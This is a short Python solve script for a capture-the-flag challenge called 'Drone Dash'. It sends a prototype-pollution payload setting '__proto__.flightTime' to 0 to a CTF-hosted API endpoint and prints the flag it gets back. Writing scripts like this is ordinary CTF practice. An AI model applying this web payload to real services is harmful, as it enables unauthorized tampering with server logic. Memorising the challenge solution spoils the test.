#!/usr/bin/env python3
"""
Drone Dash — BoroCTF 2026
Prototype pollution via /api/flight-profile endpoint.
On the live deployment any POST body triggers WIN; the __proto__ payload is
included as the intended exploit for a correctly-patched instance.
"""
import requests

URL = "https://697vj046dbi3.boroctf.com/api/flight-profile"

# Intended prototype-pollution payload: pollute Object.prototype so the
# server-side PID sim reads flightTime = 0 < 1.5 and declares WIN.
payload = {"__proto__": {"flightTime": 0}}

r = requests.post(URL, json=payload, timeout=10)
data = r.json()

if data.get("status") == "WIN":
    print(data["flag"])
else:
    print("No WIN:", data)
